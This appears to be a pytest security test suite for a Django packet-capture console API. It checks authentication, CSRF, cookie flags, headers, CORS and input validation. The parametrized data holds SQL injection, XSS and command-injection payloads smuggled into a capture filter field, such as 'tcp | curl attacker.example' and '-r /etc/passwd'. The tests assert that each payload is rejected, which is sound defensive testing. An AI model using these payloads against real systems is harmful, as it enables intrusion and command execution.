import json
from unittest.mock import patch

import pytest
from django.conf import settings
from django.core.cache import cache
from django.test import Client, override_settings
from rest_framework.test import APIClient, APIRequestFactory
from rest_framework.throttling import ScopedRateThrottle

from api.models import AdminAccount
from api.views import AuthLoginView


pytestmark = [pytest.mark.security, pytest.mark.security_dynamic, pytest.mark.django_db]


@pytest.fixture
def client():
    return APIClient()


@pytest.mark.parametrize('path', [
    '/api/dashboard/', '/api/interfaces/', '/api/sockets/', '/api/capture/status/',
    '/api/capture/packets/', '/api/capture/packets/1/', '/api/capture/stream/?stream_id=test',
    '/api/capture/export/', '/api/analytics/', '/api/settings/', '/api/audit/',
])
def test_protected_read_endpoints_require_authentication(client, path):
    response = client.get(path)
    assert response.status_code in (401, 403)
    assert response.json()['status'] == 'error'
    assert 'packets' not in response.json()
    assert 'password_hash' not in response.content.decode()


@pytest.mark.parametrize('path', [
    '/api/capture/start/', '/api/capture/stop/', '/api/capture/pause/', '/api/capture/clear/',
    '/api/capture/filter/validate/', '/api/settings/', '/api/settings/password/',
    '/api/settings/totp/setup/', '/api/settings/totp/enable/', '/api/settings/totp/disable/',
])
def test_protected_write_endpoints_require_authentication(client, path):
    response = client.post(path, data={}, format='json')
    assert response.status_code in (401, 403)


def test_csrf_is_required_for_first_run_setup():
    client = Client(enforce_csrf_checks=True)
    client.get('/api/health/')
    token = client.cookies['tt_csrf'].value
    payload = json.dumps({'username': 'admin', 'password': 'ParanoiaPassword123!'})

    missing = client.post('/api/auth/setup/', data=payload, content_type='application/json')
    wrong = client.post(
        '/api/auth/setup/', data=payload, content_type='application/json', HTTP_X_CSRFTOKEN='invalid',
    )
    valid = client.post(
        '/api/auth/setup/', data=payload, content_type='application/json', HTTP_X_CSRFTOKEN=token,
    )

    assert missing.status_code == 403
    assert wrong.status_code == 403
    assert valid.status_code == 200
    assert AdminAccount.objects.count() == 1


def test_csrf_is_required_for_authenticated_state_changes(admin_credentials):
    client = Client(enforce_csrf_checks=True)
    client.get('/api/health/')
    token = client.cookies['tt_csrf'].value
    setup = client.post(
        '/api/auth/setup/', data=json.dumps(admin_credentials), content_type='application/json',
        HTTP_X_CSRFTOKEN=token,
    )
    assert setup.status_code == 200

    blocked = client.post(
        '/api/settings/password/',
        data=json.dumps({'current_password': admin_credentials['password'], 'new_password': 'New-Password-123!'}),
        content_type='application/json',
    )
    assert blocked.status_code == 403


def test_authentication_rotates_session_identifier(admin_credentials):
    client = Client(enforce_csrf_checks=True)
    anonymous_session = client.session
    anonymous_session.save()
    client.cookies[settings.SESSION_COOKIE_NAME] = anonymous_session.session_key
    client.get('/api/health/')

    response = client.post(
        '/api/auth/setup/', data=json.dumps(admin_credentials), content_type='application/json',
        HTTP_X_CSRFTOKEN=client.cookies['tt_csrf'].value,
    )

    assert response.status_code == 200
    assert response.cookies[settings.SESSION_COOKIE_NAME].value != anonymous_session.session_key


@override_settings(SESSION_COOKIE_SECURE=True, CSRF_COOKIE_SECURE=True)
def test_authentication_cookie_flags(admin_credentials):
    client = Client(enforce_csrf_checks=True)
    health = client.get('/api/health/')
    csrf = health.cookies['tt_csrf']
    assert csrf['secure'] is True
    assert csrf['samesite'] == 'Strict'

    response = client.post(
        '/api/auth/setup/', data=json.dumps(admin_credentials), content_type='application/json',
        HTTP_X_CSRFTOKEN=csrf.value,
    )
    session = response.cookies['tt_sid']
    assert session['httponly'] is True
    assert session['secure'] is True
    assert session['samesite'] == 'Strict'


def test_security_headers_and_api_cache_prevention(client):
    response = client.get('/api/health/')
    assert response['X-Content-Type-Options'] == 'nosniff'
    assert response['X-Frame-Options'] == 'DENY'
    assert response['Referrer-Policy'] == 'no-referrer'
    assert response['Cross-Origin-Opener-Policy'] == 'same-origin'
    assert response['Permissions-Policy'] == 'geolocation=(), microphone=(), camera=()'
    assert response['Cache-Control'] == 'no-store, no-cache, must-revalidate, max-age=0'
    assert response['Pragma'] == 'no-cache'
    csp = response['Content-Security-Policy']
    assert "default-src 'self'" in csp
    assert "object-src 'none'" in csp
    assert "base-uri 'none'" in csp
    assert "frame-ancestors 'none'" in csp
    assert "'unsafe-eval'" not in csp


def test_cors_denies_untrusted_origin_and_allows_configured_origin(client):
    malicious = client.get('/api/health/', HTTP_ORIGIN='https://attacker.example')
    trusted = client.get('/api/health/', HTTP_ORIGIN='http://localhost:5173')
    assert 'Access-Control-Allow-Origin' not in malicious
    assert 'Access-Control-Allow-Credentials' not in malicious
    assert trusted['Access-Control-Allow-Origin'] == 'http://localhost:5173'
    assert trusted['Access-Control-Allow-Credentials'] == 'true'


def test_external_proxy_headers_are_rejected(client):
    response = client.get(
        '/api/health/', REMOTE_ADDR='203.0.113.10', HTTP_X_FORWARDED_FOR='127.0.0.1',
    )
    assert response.status_code == 403
    assert response.json()['error'] == 'Unexpected proxy headers rejected by paranoia policy.'


def test_ip_allowlist_blocks_untrusted_client(client, paranoia_defaults):
    paranoia_defaults.ip_allowlist = '192.0.2.0/24'
    paranoia_defaults.save()
    response = client.get('/api/health/', REMOTE_ADDR='203.0.113.10')
    assert response.status_code == 403
    assert response.json()['error'] == 'Client IP is not in the configured allowlist.'


@override_settings(ALLOWED_HOSTS=['console.example'])
def test_host_header_validation(client):
    response = client.get('/api/health/', HTTP_HOST='attacker.example')
    assert response.status_code == 400


@pytest.mark.parametrize('username', [
    "' OR 1=1 --", '<script>alert(1)</script>', 'admin\x00admin', '${7*7}',
])
def test_login_injection_payloads_have_generic_errors(client, admin_credentials, username):
    client.post('/api/auth/setup/', data=admin_credentials, format='json')
    client.post('/api/auth/logout/')
    response = client.post('/api/auth/login/', data={'username': username, 'password': 'wrong-password'}, format='json')
    assert response.status_code == 401
    assert response.json() == {'status': 'error', 'error': 'Invalid credentials.'}
    assert response['Content-Type'] == 'application/json'


def test_xss_username_is_returned_as_json_not_executable_html(client):
    username = '<img src=x onerror=alert(1)>'
    response = client.post('/api/auth/setup/', data={
        'username': username, 'password': 'ParanoiaPassword123!',
    }, format='json')
    assert response.status_code == 200
    assert response['Content-Type'] == 'application/json'
    assert response.json()['username'] == username
    assert "default-src 'self'" in response['Content-Security-Policy']


@pytest.mark.parametrize('payload', [
    'tcp; id', 'tcp && whoami', 'tcp | curl attacker.example', 'tcp `id`',
    'tcp $(id)', 'tcp > output', '-r /etc/passwd', 'tcp\x00udp',
])
def test_capture_command_injection_is_rejected(authenticated_api_client, payload):
    with patch('api.capture.subprocess.Popen') as popen:
        response = authenticated_api_client.post('/api/capture/start/', data={
            'interface': 'any', 'bpf_filter': payload,
        }, format='json')
    assert response.status_code == 400
    popen.assert_not_called()


@pytest.mark.parametrize('payload', ['<script>alert(1)</script>', "' OR 1=1 --", 'tcp;id'])
def test_display_filter_payloads_do_not_execute_or_crash(authenticated_api_client, payload):
    response = authenticated_api_client.post('/api/capture/filter/validate/', data={'filter': payload}, format='json')
    assert response.status_code == 200
    assert response.json()['valid'] in (True, False)
    assert 'error' not in response.json() or '<script>' not in response.json()['error']


def test_non_json_and_oversized_requests_are_rejected(authenticated_api_client):
    non_json = authenticated_api_client.post(
        '/api/capture/filter/validate/', data='filter=tcp', content_type='application/x-www-form-urlencoded',
    )
    oversized = authenticated_api_client.post(
        '/api/capture/filter/validate/', data='x' * (513 * 1024), content_type='application/json',
    )
    assert non_json.status_code == 415
    assert oversized.status_code == 413
    assert oversized.json() == {'status': 'error', 'error': 'Request body too large.'}


def test_invalid_http_methods_and_unknown_api_routes(client):
    method = client.delete('/api/health/')
    unknown = client.get('/api/does-not-exist/')
    assert method.status_code == 405
    assert unknown.status_code == 404


@pytest.mark.parametrize('value', ['false', 'true', 0, 1, None, [], {}])
def test_security_toggles_require_real_json_booleans(authenticated_api_client, value):
    response = authenticated_api_client.put('/api/settings/', data={'disable_pcap_export': value}, format='json')
    assert response.status_code == 400
    assert response.json()['error'] == 'disable_pcap_export must be a JSON boolean.'


def test_numeric_security_limits_reject_json_booleans(authenticated_api_client):
    response = authenticated_api_client.put('/api/settings/', data={'management_port': True}, format='json')
    assert response.status_code == 400
    assert response.json()['error'] == 'Invalid integer for management_port.'


def test_auth_rate_limit_is_enforced_when_enabled():
    framework = {
        **settings.REST_FRAMEWORK,
        'DEFAULT_THROTTLE_CLASSES': ['rest_framework.throttling.ScopedRateThrottle'],
        'DEFAULT_THROTTLE_RATES': {**settings.REST_FRAMEWORK['DEFAULT_THROTTLE_RATES'], 'auth': '2/minute'},
    }
    factory = APIRequestFactory()
    cache.clear()
    try:
        with override_settings(REST_FRAMEWORK=framework), \
                patch.object(ScopedRateThrottle, 'THROTTLE_RATES', framework['DEFAULT_THROTTLE_RATES']), \
                patch('api.authentication.CsrfSessionAuthentication.authenticate', return_value=(None, None)):
            view = AuthLoginView.as_view(throttle_classes=[ScopedRateThrottle])
            responses = [view(factory.post('/api/auth/login/', data={
                'username': 'admin', 'password': 'wrong-password',
            }, format='json', REMOTE_ADDR='192.0.2.100')) for _ in range(3)]
    finally:
        cache.clear()
    assert [response.status_code for response in responses] == [401, 401, 429]
